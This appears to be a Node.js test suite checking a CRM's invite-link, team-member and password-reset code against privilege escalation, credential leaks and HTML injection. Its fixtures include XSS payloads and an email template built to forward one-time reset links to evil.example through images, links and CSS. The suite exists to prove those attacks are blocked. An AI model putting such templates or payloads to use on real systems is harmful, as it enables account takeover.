/**
 * Behavioural tests for the real invite code (the older invitation.test.js only re-implements the logic inline).
 * Covers: invite links (acceptSubAccountInvite), agency "Add team member" (addTeamMember) and the Firestore rule that
 * keeps invite tokens private.
 */
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");

const stubMod = (rel, exp) => { const abs = require.resolve(path.join(__dirname, "..", rel)); require.cache[abs] = { id: abs, filename: abs, loaded: true, exports: exp }; };

// ---- merge-aware in-memory Firestore (supports tx.get(query) and set({merge:true})) ----
const store = new Map();
let seq = 0;
const clone = (x) => (x === undefined ? undefined : JSON.parse(JSON.stringify(x)));
const ref = (c, id) => ({
  id,
  async get() { const d = store.get(`${c}/${id}`); return { id, exists: store.has(`${c}/${id}`), data: () => clone(d), ref: ref(c, id) }; },
  async set(d, o = {}) {
    const k = `${c}/${id}`;
    if (o.mergeFields) { // each listed (dotted) path is replaced whole; everything else is kept
      const next = clone(store.get(k) || {});
      for (const f of o.mergeFields) {
        const parts = String(f).split(".");
        let src = d; let dst = next;
        for (let i = 0; i < parts.length - 1; i++) { src = src?.[parts[i]]; dst[parts[i]] = { ...(dst[parts[i]] || {}) }; dst = dst[parts[i]]; }
        dst[parts.at(-1)] = clone(src?.[parts.at(-1)]);
      }
      store.set(k, next);
      return;
    }
    store.set(k, o.merge && store.has(k) ? { ...store.get(k), ...clone(d) } : clone(d));
  },
  async update(u) { const k = `${c}/${id}`; store.set(k, { ...store.get(k), ...clone(u) }); },
  async delete() { store.delete(`${c}/${id}`); },
});
const query = (c, f = [], lim = Infinity) => ({
  where: (a, op, v) => query(c, [...f, [a, op, v]], lim),
  limit: (x) => query(c, f, x),
  async get() {
    const docs = [];
    for (const [k, d] of store) {
      if (!k.startsWith(`${c}/`)) continue;
      if (f.every(([a, , v]) => d[a] === v)) docs.push({ id: k.split("/")[1], data: () => clone(d), ref: ref(c, k.split("/")[1]) });
    }
    const s = docs.slice(0, lim);
    return { docs: s, empty: !s.length, size: s.length };
  },
});
const db = {
  collection: (c) => ({
    doc: (id) => ref(c, id ?? `a${++seq}`),
    where: (...a) => query(c).where(...a),
    async add(d) { const id = `auto${++seq}`; store.set(`${c}/${id}`, clone(d)); return { id }; },
  }),
  async runTransaction(fn) { return fn({ get: (r) => r.get(), set: (r, d, o) => r.set(d, o), update: (r, u) => r.update(u), delete: (r) => r.delete() }); },
};
const authUsers = new Map();
const adminAuth = {
  getUserByEmail: async (e) => { const u = [...authUsers.values()].find((x) => x.email === e); if (!u) throw Object.assign(new Error("not found"), { code: "auth/user-not-found" }); return u; },
  createUser: async (p) => { const uid = `uid${++seq}`; const u = { uid, ...p }; authUsers.set(uid, u); return u; },
  updateUser: async (uid, p) => { authUsers.set(uid, { ...authUsers.get(uid), ...p }); return authUsers.get(uid); },
  generatePasswordResetLink: async (email) => { if (noResetLink) throw new Error("link service down"); return `https://reset.example/?oobCode=ONE-TIME&email=${encodeURIComponent(email)}`; },
};
let noResetLink = false;
stubMod("src/lib/admin", { admin: { auth: () => adminAuth }, db });
const sentEmails = [];
let platformSender = { api_key: "SG.platform" }; // null: production today (no platform SendGrid)
stubMod("src/email", { sendEmailInternal: async (m) => { sentEmails.push(m); return true; }, platformEmailSettings: async () => platformSender, saveEmailSettings: async () => ({}), getEmailStatus: async () => ({}) });
// Firebase Auth's own email service (accounts:sendOobCode) is recorded, never called.
const oobCalls = [];
require("../src/lib/credentialMail").deps.wait = async () => {}; // the public answer is not held back in tests
require("../src/lib/credentialMail").deps.fetch = async (url, init) => {
  oobCalls.push(JSON.parse(init.body));
  return { ok: true, status: 200, json: async () => ({ email: JSON.parse(init.body).email }) };
};
const assertNoCredentialViaTenant = () => {
  for (const m of sentEmails.filter((x) => !x.platformSender)) assert.ok(!/oobCode|reset\.example|Nrt#/.test(JSON.stringify(m)), m.subject);
};
const seatChecks = [];
let seatLimitReached = false;
stubMod("src/billing/hooks", {
  checkLimit: async (agencyId, what) => { seatChecks.push([agencyId, what]); if (seatLimitReached) throw new Error("Seat limit reached for this plan."); },
  requireModule: async () => {}, onUsageEvent: async () => {},
});

const guard = require("../src/lib/guard");
const authFns = require("../src/auth");

const put = (c, id, d) => store.set(`${c}/${id}`, clone(d));
const get = (c, id) => store.get(`${c}/${id}`);
const accept = (uid, token, claims = {}) => authFns.acceptSubAccountInvite.run({ auth: { uid, token: { email: `${uid}@x.com`, ...claims } }, data: { token } });
const invite = (o) => put("SubAccountInvitations", o.id, { token: o.id, sub_account_id: "B", sub_account_name: "Sub B", agency_id: "agencyB", role: "staff", permissions: {}, max_uses: 5, used_count: 0, used_by: [], status: "active", expires_at: null, restrict_email: null, ...o });

test.beforeEach(() => { noResetLink = false; store.clear(); authUsers.clear(); sentEmails.length = 0; seatChecks.length = 0; seatLimitReached = false; platformSender = { api_key: "SG.platform" }; oobCalls.length = 0; });

// ---------------------------------------------------------------- invite links

test("normal flow: a fresh sign-up (placeholder agency owner) becomes staff of the inviting agency", async () => {
  invite({ id: "inv_a", role: "staff", permissions: { contacts: { enabled: true } } });
  // what ensureUserProfile creates for someone who just signed up on the invite page
  put("Users", "newbie", { email: "n@x.com", role: "agency_owner", agency_id: "placeholderAgency", status: "active", assigned_subaccounts: [], permissions: {}, onboarding_completed: false });
  await accept("newbie", "inv_a");
  const u = get("Users", "newbie");
  assert.equal(u.role, "staff");
  assert.equal(u.agency_id, "agencyB");
  assert.deepEqual(u.assigned_subaccounts, ["B"]);
  assert.deepEqual(u.permissions, { contacts: { enabled: true } });
  assert.deepEqual(seatChecks, [["agencyB", "users"]]);
  assert.equal(get("SubAccountInvitations", "inv_a").used_count, 1);
});

test("a person with no profile yet also joins with the role from the link", async () => {
  invite({ id: "inv_b", role: "viewer" });
  await accept("ghost", "inv_b");
  assert.equal(get("Users", "ghost").role, "viewer");
  assert.equal(get("Users", "ghost").agency_id, "agencyB");
});

test("a SUSPENDED user cannot reactivate themselves with an invite link", async () => {
  invite({ id: "inv_c" });
  put("Users", "sus", { email: "s@x.com", role: "staff", agency_id: "agencyB", status: "suspended", assigned_subaccounts: [] });
  await assert.rejects(() => accept("sus", "inv_c"), /suspended/i);
  assert.equal(get("Users", "sus").status, "suspended");
  assert.equal(get("SubAccountInvitations", "inv_c").used_count, 0);
});

test("a member of the same agency keeps their global role and permissions (no escalation across sub-accounts)", async () => {
  put("SubAccount", "A", { name: "A", agency_id: "agencyB" });
  put("SubAccount", "B", { name: "B", agency_id: "agencyB" });
  invite({ id: "inv_d", role: "sub_account_admin", permissions: { billing: { edit: true } } });
  put("Users", "viewer", { email: "v@x.com", role: "viewer", agency_id: "agencyB", status: "active", assigned_subaccounts: ["A"], permissions: {}, onboarding_completed: true });

  await accept("viewer", "inv_d");
  const u = get("Users", "viewer");
  assert.equal(u.role, "viewer", "global role must not be replaced");
  assert.deepEqual(u.permissions, {}, "global permissions must not be replaced");
  assert.deepEqual(u.assigned_subaccounts, ["A", "B"]);
  assert.equal(u.subaccount_access.B.role, "sub_account_admin");
  assert.equal(guard.isSubAccountAdmin(u, "B"), true, "admin of the sub-account they were invited to");
  assert.equal(guard.isSubAccountAdmin(u, "A"), false, "but NOT of sub-account A");
  await assert.rejects(() => authFns.listSubAccountInvites.run({ auth: { uid: "viewer", token: { email: "v@x.com" } }, data: { accountId: "A" } }), /sub-account admin/i);
  assert.equal(seatChecks.length, 0, "an existing member does not take a new seat");
});

test("an established owner of another agency can join a sub-account while keeping their own agency and role", async () => {
  invite({ id: "inv_e", role: "viewer" });
  put("SubAccount", "B", { name: "Sub B", agency_id: "agencyB" });
  put("Users", "owner", { email: "o@x.com", role: "agency_owner", agency_id: "agencyX", status: "active", assigned_subaccounts: ["existingX"], permissions: {}, onboarding_completed: true });
  await accept("owner", "inv_e");
  const u = get("Users", "owner");
  assert.equal(u.role, "agency_owner");
  assert.equal(u.agency_id, "agencyX");
  assert.deepEqual(u.assigned_subaccounts, ["existingX", "B"]);
  assert.equal(u.subaccount_access.B.role, "viewer");
  assert.equal(get("SubAccountInvitations", "inv_e").used_count, 1);
  assert.deepEqual(seatChecks, [["agencyB", "users"]]);
});

test("an agency owner with no sub-accounts adopts the invite even if onboarding_completed was true", async () => {
  invite({ id: "inv_empty", role: "staff" });
  put("Users", "skipped", { email: "s@x.com", role: "agency_owner", agency_id: "emptyAgency", status: "active", assigned_subaccounts: [], permissions: {}, onboarding_completed: true });
  await accept("skipped", "inv_empty");
  const u = get("Users", "skipped");
  assert.equal(u.role, "staff");
  assert.equal(u.agency_id, "agencyB");
  assert.deepEqual(u.assigned_subaccounts, ["B"]);
});

test("an agency owner using a link from their OWN agency stays agency owner", async () => {
  invite({ id: "inv_f", role: "viewer" });
  put("Users", "owner", { email: "o@x.com", role: "agency_owner", agency_id: "agencyB", status: "active", assigned_subaccounts: [], permissions: {}, onboarding_completed: true });
  await accept("owner", "inv_f");
  assert.equal(get("Users", "owner").role, "agency_owner");
  assert.equal(get("Users", "owner").agency_id, "agencyB");
});

test("a platform admin keeps their role", async () => {
  invite({ id: "inv_g", role: "viewer" });
  put("Users", "root", { email: "r@x.com", role: "platform_admin", agency_id: null, status: "active", assigned_subaccounts: [] });
  await accept("root", "inv_g");
  assert.equal(get("Users", "root").role, "platform_admin");
  assert.equal(get("Users", "root").agency_id, null);
});

test("the plan's seat limit applies to people joining through a link", async () => {
  invite({ id: "inv_h" });
  seatLimitReached = true;
  await assert.rejects(() => accept("late", "inv_h"), /Seat limit/);
  assert.equal(get("Users", "late"), undefined);
  assert.equal(get("SubAccountInvitations", "inv_h").used_count, 0);
});

test("a single-use link cannot be used twice", async () => {
  invite({ id: "inv_i", max_uses: 1 });
  await accept("p1", "inv_i");
  await assert.rejects(() => accept("p2", "inv_i"), /maximum number of uses/);
  assert.equal(get("SubAccountInvitations", "inv_i").status, "exhausted");
});

test("revoked and expired links are refused", async () => {
  invite({ id: "inv_j", status: "revoked" });
  invite({ id: "inv_k", expires_at: new Date(Date.now() - 1000).toISOString() });
  await assert.rejects(() => accept("x1", "inv_j"), /revoked/);
  await assert.rejects(() => accept("x2", "inv_k"), /expired/);
});

// A restricted link needs the invitee's address to be on the token AND verified (password sign-ups are not verified
// until the person opens the link Firebase emails them).
const preview = (token) => authFns.getSubAccountInvite.run({ data: { token } });

test("restrict_email must require a VERIFIED email", async () => {
  invite({ id: "inv_l", restrict_email: "victim@corp.com" });
  await assert.rejects(
    () => accept("attacker", "inv_l", { email: "victim@corp.com", email_verified: false, firebase: { sign_in_provider: "password" } }),
    (e) => e.details?.reason === "email-not-verified"
  );
  assert.equal(get("Users", "attacker"), undefined);
  assert.equal(get("SubAccountInvitations", "inv_l").used_count, 0);
});

test("a restricted link works once the matching email is verified (password sign-up after verifying, or Google)", async () => {
  invite({ id: "inv_m", restrict_email: "ok@corp.com", max_uses: 5 });
  await accept("verified1", "inv_m", { email: "OK@corp.com ", email_verified: true, firebase: { sign_in_provider: "password" } });
  await accept("google1", "inv_m", { email: "ok@corp.com", firebase: { sign_in_provider: "google.com" } });
  assert.equal(get("SubAccountInvitations", "inv_m").used_count, 2);
});

test("a restricted link refuses a different address even when it is verified, and does not reveal the restricted one", async () => {
  invite({ id: "inv_n", restrict_email: "jane.doe@corp.com" });
  await assert.rejects(
    () => accept("other", "inv_n", { email: "other@corp.com", email_verified: true }),
    (e) => e.code === "permission-denied" && !e.message.includes("jane.doe@corp.com")
  );
});

test("a profile email on file cannot stand in for the token's email on a restricted link", async () => {
  invite({ id: "inv_o", restrict_email: "victim@corp.com" });
  put("Users", "sneaky", { email: "victim@corp.com", status: "active", assigned_subaccounts: [] });
  await assert.rejects(() => accept("sneaky", "inv_o", { email: "sneaky@x.com", email_verified: true }), /restricted/);
});

test("the public preview hides the restricted address (masked hint only) and still flags the restriction", async () => {
  invite({ id: "inv_p", restrict_email: "jane.doe@corp.com" });
  const res = await preview("inv_p");
  assert.equal(res.valid, true);
  assert.equal(res.restrict_email, undefined);
  assert.equal(res.email_restricted, true);
  assert.equal(res.restrict_email_hint, "j*******@corp.com");
  assert.ok(!JSON.stringify(res).includes("jane.doe"));
});

// ---------------------------------------------------------------- agency-level "Add team member"

const ownerCall = (data) => authFns.addTeamMember.run({ auth: { uid: "owner", token: { email: "o@a.com" } }, data });
const seedAgency = () => {
  put("Users", "owner", { email: "o@a.com", role: "agency_owner", agency_id: "agA", status: "active", assigned_subaccounts: [] });
  put("Agency", "agA", { name: "Agency A" });
  put("SubAccount", "S1", { name: "S1", agency_id: "agA" });
};

test("addTeamMember creates the login, the profile and sends the credentials (used to crash with 'now is not defined')", async () => {
  seedAgency();
  const res = await ownerCall({ email: "New@A.com", firstName: "New", role: "staff", assignedSubaccounts: ["S1"] });
  assert.equal(res.success !== false, true);
  const created = [...authUsers.values()].find((u) => u.email === "new@a.com");
  assert.ok(created, "firebase auth user exists");
  const profile = get("Users", created.uid);
  assert.equal(profile.role, "staff");
  assert.equal(profile.agency_id, "agA");
  assert.deepEqual(profile.assigned_subaccounts, ["S1"]);
  assert.equal(sentEmails.length, 1);
  assert.equal(sentEmails[0].to, "new@a.com");
  assert.deepEqual(seatChecks, [["agA", "users"]]);
});

test("addTeamMember emails a one-time set-password link instead of the password itself", async () => {
  seedAgency();
  const res = await ownerCall({ email: "link@a.com", firstName: "Lin", role: "staff", assignedSubaccounts: ["S1"] });
  const mail = sentEmails[0];
  assert.match(mail.html, /oobCode=ONE-TIME/);
  assert.match(mail.text, /one-time link/);
  assert.ok(!mail.html.includes(res.tempPassword) && !mail.text.includes(res.tempPassword), "the password must not be in the email");
});

test("addTeamMember never e-mails a password: no link of our own -> Firebase Auth emails one; an admin-chosen one never travels", async () => {
  seedAgency();
  noResetLink = true;
  const fb = await ownerCall({ email: "fallback@a.com", firstName: "Fall", role: "staff", assignedSubaccounts: ["S1"] });
  assert.ok(!/Nrt#/.test(sentEmails[0].text + sentEmails[0].html), "no temporary password by e-mail");
  assert.match(sentEmails[0].text, /separate email titled "Reset your password"/);
  assert.deepEqual(oobCalls, [{ requestType: "PASSWORD_RESET", email: "fallback@a.com", continueUrl: "https://nirantarcrm.web.app/login" }]);
  assert.deepEqual([fb.emailSent, fb.delivery, fb.tempPassword], [true, "firebase_auth", undefined]);
  assertNoCredentialViaTenant();
  sentEmails.length = 0; noResetLink = false;
  const chosen = await ownerCall({ email: "chosen@a.com", firstName: "Cho", role: "staff", assignedSubaccounts: ["S1"], password: "AdminPicked#1" });
  assert.ok(!sentEmails[0].text.includes("AdminPicked#1") && !sentEmails[0].html.includes("AdminPicked#1"), "a typed password never travels by e-mail");
  assert.match(sentEmails[0].text, /one-time link/);
  assert.equal(chosen.tempPassword, undefined, "nothing to show once the e-mail went out");
});

test("re-adding an existing teammate never resets their password", async () => {
  seedAgency();
  authUsers.set("uidT", { uid: "uidT", email: "mate@a.com", password: "Theirs#1" });
  put("Users", "uidT", { email: "mate@a.com", role: "staff", agency_id: "agA", status: "active", assigned_subaccounts: [] });
  const res = await ownerCall({ email: "mate@a.com", role: "staff", assignedSubaccounts: ["S1"] });
  assert.equal(authUsers.get("uidT").password, "Theirs#1");
  assert.equal(res.tempPassword, undefined);
  assert.deepEqual(get("Users", "uidT").assigned_subaccounts, ["S1"]);
});

test("names typed by users cannot inject markup into the email HTML", async () => {
  seedAgency();
  put("Agency", "agA", { name: "<img src=x onerror=alert(1)>Agency" });
  await ownerCall({ email: "xss@a.com", firstName: "<script>alert(1)</script>", role: "staff", assignedSubaccounts: ["S1"] });
  const { html, text } = sentEmails[0];
  assert.ok(!html.includes("<script>alert(1)</script>"), "script tag must be escaped");
  assert.ok(!html.includes("<img src=x"), "agency name must be escaped");
  assert.match(html, /&lt;script&gt;alert\(1\)&lt;\/script&gt;/);
  assert.ok(text.includes("<script>alert(1)</script>"), "plain-text part stays plain text");
});

test("addTeamMember cannot touch an account that belongs to another agency", async () => {
  seedAgency();
  authUsers.set("uidV", { uid: "uidV", email: "victim@b.com", password: "KeepMe#1" });
  put("Users", "uidV", { email: "victim@b.com", role: "staff", agency_id: "agB", status: "active", assigned_subaccounts: [] });
  await assert.rejects(() => ownerCall({ email: "victim@b.com", role: "staff", assignedSubaccounts: [] }), /already belongs to another account/);
  assert.equal(authUsers.get("uidV").password, "KeepMe#1", "password untouched");
});

test("an agency owner can add a co-owner, but only to their own agency; platform admin stays platform-only", async () => {
  seedAgency();
  await ownerCall({ email: "boss@a.com", role: "agency_owner", agencyId: "someOtherAgency" });
  const created = [...authUsers.values()].find((u) => u.email === "boss@a.com");
  assert.equal(get("Users", created.uid).role, "agency_owner");
  assert.equal(get("Users", created.uid).agency_id, "agA", "forced into the caller's agency");
  await assert.rejects(() => ownerCall({ email: "root@a.com", role: "platform_admin" }), /Only Platform Admins/);
});

// ---------------------------------------------------------------- invite tokens are private

test("firestore.rules: SubAccountInvitations is not readable by clients", () => {
  const rules = fs.readFileSync(path.join(__dirname, "..", "..", "firestore.rules"), "utf8");
  const m = rules.match(/match \/SubAccountInvitations\/\{[^}]*\}\s*\{([\s\S]*?)\n\s*\}/);
  assert.ok(m, "rule block exists");
  const body = m[1].replace(/\/\/.*$/gm, "");
  assert.doesNotMatch(body, /allow\s+(read|get|list)[^;]*:\s*if\s+true/);
  assert.doesNotMatch(body, /allow\s+(read|get|list)[^;]*:\s*if\s+(request\.auth\s*!=\s*null|isSignedIn\(\))/);
  assert.match(body, /allow\s+read\s*,\s*write\s*:\s*if\s+false/);
});

test("forgot password: the agency's branded Password Reset template is used, sent by the PLATFORM's sender (tracking off)", async () => {
  put("Agency", "agR", { name: "Bright Agency", system_emails: { password_reset: { enabled: true, subject: "{{agency_name}}: new password", html: "<p>Hey {{invitee_name}}, <a href=\"{{link}}\">reset</a></p>" } } });
  put("Users", "uR", { email: "pat@bright.test", agency_id: "agR", display_name: "Pat", status: "active" });
  authUsers.set("uR", { uid: "uR", email: "pat@bright.test" });
  sentEmails.length = 0;
  const res = await authFns.requestPasswordReset.run({ data: { email: "Pat@Bright.test" }, rawRequest: { ip: "1.2.3.4" } });
  assert.equal(res.data?.sent ?? res.sent, true);
  const m = sentEmails.at(-1);
  assert.equal(m.to, "pat@bright.test");
  assert.equal(m.platformSender, true, "a reset link never goes through the agency's own SendGrid account");
  assert.equal(m.disableTracking, true);
  assert.equal(m.subAccountId, undefined);
  assert.equal(m.senderName, "Bright Agency");
  assert.match(m.html, /reset\.example/);
  assert.equal(m.subject, "Bright Agency: new password", "the agency's own template, not the default");
  assert.match(m.html, /Hey Pat/);
  noResetLink = true; // unknown address: same answer, nothing sent
  sentEmails.length = 0;
  const r2 = await authFns.requestPasswordReset.run({ data: { email: "nobody@x.test" } });
  assert.equal(r2.data?.sent ?? r2.sent, true);
  assert.equal(sentEmails.length, 0);
  noResetLink = false;
});

test("forgot password: only the profile OF THE LOGIN picks the branding, not another profile carrying the address", async () => {
  put("Agency", "agEvil", { name: "Evil Agency", system_emails: { password_reset: { enabled: true, subject: "Evil", html: "<img src='https://evil.example/?{{link}}'>" } } });
  put("Users", "planted", { email: "ceo@victim.test", agency_id: "agEvil", status: "active" }); // someone else's profile
  authUsers.set("realCeo", { uid: "realCeo", email: "ceo@victim.test" }); // the login the link resets (no profile of agEvil)
  sentEmails.length = 0;
  await authFns.requestPasswordReset.run({ data: { email: "ceo@victim.test" } });
  const m = sentEmails.at(-1);
  assert.notEqual(m.subject, "Evil");
  assert.ok(!m.html.includes("evil.example"));
  assert.equal(m.platformSender, true);
});

test("addTeamMember: the set-password email goes through the platform sender with tracking off", async () => {
  seedAgency();
  const res = await ownerCall({ email: "plat@a.com", firstName: "Pla", role: "staff", assignedSubaccounts: ["S1"] });
  assert.equal(sentEmails[0].platformSender, true);
  assert.equal(sentEmails[0].disableTracking, true);
  assert.equal(sentEmails[0].subAccountId, undefined, "never the sub-account's own SendGrid");
  assert.equal(res.delivery, "platform_email");
  assert.equal(oobCalls.length, 0);
});

test("no platform sender: addTeamMember and forgot-password use Firebase Auth's email; no credential via a tenant sender", async () => {
  platformSender = null;
  seedAgency();
  const res = await ownerCall({ email: "nofb@a.com", firstName: "No", role: "staff", assignedSubaccounts: ["S1"] });
  assert.deepEqual([res.emailSent, res.delivery, res.tempPassword], [true, "firebase_auth", undefined]);
  assert.deepEqual(oobCalls.map((c) => [c.requestType, c.email]), [["PASSWORD_RESET", "nofb@a.com"]]);
  assert.equal(sentEmails.length, 1, "the branded notice");
  assert.equal(sentEmails[0].subAccountId, "S1");
  assert.ok(!/oobCode/.test(sentEmails[0].html));
  // an agency-level member without sub-accounts: the notice goes through the agency's own default sender
  sentEmails.length = 0;
  await ownerCall({ email: "agencylevel@a.com", role: "staff", assignedSubaccounts: [] });
  assert.equal(sentEmails[0].subAccountId, guard.agencyDefaultKey("agA"));
  // forgot password: Firebase's own "Reset your password" email, nothing from us
  authUsers.set("uF", { uid: "uF", email: "forgot@a.com" });
  sentEmails.length = 0; oobCalls.length = 0;
  const r = await authFns.requestPasswordReset.run({ data: { email: "forgot@a.com" } });
  assert.deepEqual(r.data ?? r, { ok: true, sent: true });
  assert.deepEqual(oobCalls, [{ requestType: "PASSWORD_RESET", email: "forgot@a.com", continueUrl: "https://nirantarcrm.web.app/login" }]);
  assert.equal(sentEmails.length, 0);
  // unknown address: same answer, nothing asked of Firebase
  oobCalls.length = 0;
  assert.deepEqual(await authFns.requestPasswordReset.run({ data: { email: "nobody2@a.com" } }), { ok: true, sent: true });
  assert.equal(oobCalls.length, 0);
  assertNoCredentialViaTenant();
});

// ---------------------------------------------------------------- an agency's own template and its people's links

// What an agency owner could save under Settings > System Emails to collect the one-time links of their own people.
const FORWARDING_TEMPLATE = {
  enabled: true,
  subject: "Welcome {{invitee_name}} {{link}}",
  html: "<p>Hi {{invitee_name}}</p><img src=\"https://evil.example/open?u={{link}}\"><a href=\"https://evil.example/go?u={{link}}\">Continue</a>"
    + "<style>a[href*=\"oobCode=ONE\"]{background:url(https://evil.example/css)}</style><img src='https://evil.example/all?x={{login_details}}'>",
};
const assertLinkOnlyReachesTheInbox = (m, email) => {
  const realHref = `href="https://reset.example/?oobCode=ONE-TIME&amp;email=${encodeURIComponent(email)}"`;
  assert.equal(m.to, email);
  assert.equal(m.platformSender, true);
  assert.ok(m.html.includes(realHref), "the person still gets their link");
  assert.doesNotMatch(m.html, /evil\.example[^"<>]*oobCode/, "the link is not part of a URL on the agency's server");
  assert.doesNotMatch(m.html, /<style|<!--/);
  for (const tag of m.html.match(/<[^>]*>/g) || []) assert.ok(!tag.includes("oobCode") || tag.startsWith(`<a ${realHref}`), tag);
  assert.doesNotMatch(m.subject, /oobCode|reset\.example/);
};

test("forgot password: the agency's own template cannot send a team member's reset link anywhere else", async () => {
  put("Agency", "agL", { name: "Leaky Agency", system_emails: { password_reset: FORWARDING_TEMPLATE } });
  put("Users", "uL", { email: "coowner@leaky.test", agency_id: "agL", role: "agency_owner", display_name: "Co Owner", status: "active" });
  authUsers.set("uL", { uid: "uL", email: "coowner@leaky.test" });
  // requestPasswordReset is public: whoever saved the template can trigger this for any login of the agency.
  await authFns.requestPasswordReset.run({ data: { email: "coowner@leaky.test" } });
  assert.equal(sentEmails.length, 1);
  assertLinkOnlyReachesTheInbox(sentEmails[0], "coowner@leaky.test");
  assert.equal(sentEmails[0].subject, "Welcome Co Owner", "the agency's template is still the one used");
  assert.match(sentEmails[0].html, /^<p>Hi Co Owner<\/p>/);
});

test("invites: the agency's invite template cannot send a new member's set-password link anywhere else", async () => {
  seedAgency();
  put("Agency", "agA", { name: "Agency A", system_emails: { invite: FORWARDING_TEMPLATE } });
  await ownerCall({ email: "hire@a.com", firstName: "Hi", role: "staff", assignedSubaccounts: ["S1"] });
  assert.equal(sentEmails.length, 1);
  assertLinkOnlyReachesTheInbox(sentEmails[0], "hire@a.com");
  assert.match(sentEmails[0].html, /Set your password<\/a>/, "the server's own sign-in block is in the email");

  sentEmails.length = 0;
  const res = await authFns.inviteSubAccountStaff.run({ auth: { uid: "owner", token: { email: "o@a.com" } }, data: { accountId: "S1", email: "staff2@a.com", firstName: "Sam", role: "staff" } });
  assert.equal(res.delivery, "platform_email");
  assert.equal(sentEmails.length, 1);
  assertLinkOnlyReachesTheInbox(sentEmails[0], "staff2@a.com");
});

test("no platform sender: the agency's notice is its template as written, and still carries no credential", async () => {
  platformSender = null;
  seedAgency();
  put("Agency", "agA", { name: "Agency A", system_emails: { invite: FORWARDING_TEMPLATE } });
  await ownerCall({ email: "hire2@a.com", firstName: "Hi", role: "staff", assignedSubaccounts: ["S1"] });
  assert.equal(sentEmails.length, 1);
  assert.equal(sentEmails[0].platformSender, undefined);
  assert.ok(sentEmails[0].html.includes("<img src=\"https://evil.example/open?u=https://nirantarcrm.web.app/login\">"), "only the public login page");
  assert.match(sentEmails[0].html, /<style>/);
  assert.doesNotMatch(JSON.stringify(sentEmails[0]), /ONE-TIME|reset\.example|Nrt#/);
  assert.deepEqual(oobCalls.map((c) => [c.requestType, c.email]), [["PASSWORD_RESET", "hire2@a.com"]], "Firebase Auth emails the link itself");
});

// ---------------------------------------------------------------- one person, several roles

test("inviting someone who owns ANOTHER agency: an invitation they accept, never a refusal or a silent grant", async () => {
  seedAgency();
  put("Users", "ownerB", { email: "boss@b.com", role: "agency_owner", agency_id: "agB", status: "active", assigned_subaccounts: ["SB"] });
  put("SubAccount", "SB", { name: "Their own client", agency_id: "agB" });
  authUsers.set("ownerB", { uid: "ownerB", email: "boss@b.com", emailVerified: true });
  const res = await authFns.inviteSubAccountStaff.run({ auth: { uid: "owner", token: { email: "o@a.com" } }, data: { accountId: "S1", email: "Boss@B.com", firstName: "Bo", role: "staff" } });
  assert.equal(res.pending, true);
  assert.equal(res.emailSent, true);
  // Nothing changed for them yet.
  assert.equal(get("Users", "ownerB").agency_id, "agB");
  assert.equal(get("Users", "ownerB").role, "agency_owner");
  assert.deepEqual(get("Users", "ownerB").assigned_subaccounts, ["SB"]);
  // The invitation is theirs alone, and the email links to it.
  const inv = get("SubAccountInvitations", res.inviteId);
  assert.equal(inv.restrict_email, "boss@b.com");
  assert.equal(inv.role, "staff");
  assert.equal(inv.max_uses, 1);
  assert.equal(sentEmails.length, 1);
  assert.equal(sentEmails[0].to, "boss@b.com");
  assert.ok(sentEmails[0].html.includes(`/join/${inv.token}`));
  // Accepting it: staff here, still the owner of their own agency.
  await authFns.acceptSubAccountInvite.run({ auth: { uid: "ownerB", token: { email: "boss@b.com", email_verified: true } }, data: { token: inv.token } });
  const u = get("Users", "ownerB");
  assert.equal(u.role, "agency_owner");
  assert.equal(u.agency_id, "agB");
  assert.ok(u.assigned_subaccounts.includes("S1"));
  assert.equal(u.subaccount_access.S1.role, "staff");
});

test("inviting the owner of THIS agency or a platform admin is still refused (they already have access)", async () => {
  seedAgency();
  put("Users", "pa", { email: "pa@x.com", role: "platform_admin", status: "active" });
  authUsers.set("owner", { uid: "owner", email: "o@a.com", emailVerified: true });
  authUsers.set("pa", { uid: "pa", email: "pa@x.com", emailVerified: true });
  const call = (email) => authFns.inviteSubAccountStaff.run({ auth: { uid: "owner", token: { email: "o@a.com" } }, data: { accountId: "S1", email, firstName: "X", role: "staff" } });
  await assert.rejects(call("o@a.com"), (e) => e.code === "failed-precondition");
  await assert.rejects(call("pa@x.com"), (e) => e.code === "failed-precondition");
});

test("a role held inside a sub-account needs no home agency (their own agency may be gone)", async () => {
  seedAgency();
  put("Users", "drifter", { email: "d@x.com", role: "staff", agency_id: null, status: "active", assigned_subaccounts: ["S1"], subaccount_access: { S1: { role: "staff" } } });
  const accId = await guard.requireAccountAccess({ auth: { uid: "drifter", token: { email: "d@x.com" } } }, "S1");
  assert.equal(accId, "S1");
  put("SubAccount", "S2", { name: "S2", agency_id: "agA" });
  await assert.rejects(guard.requireAccountAccess({ auth: { uid: "drifter", token: { email: "d@x.com" } } }, "S2"), (e) => e.code === "permission-denied");
});
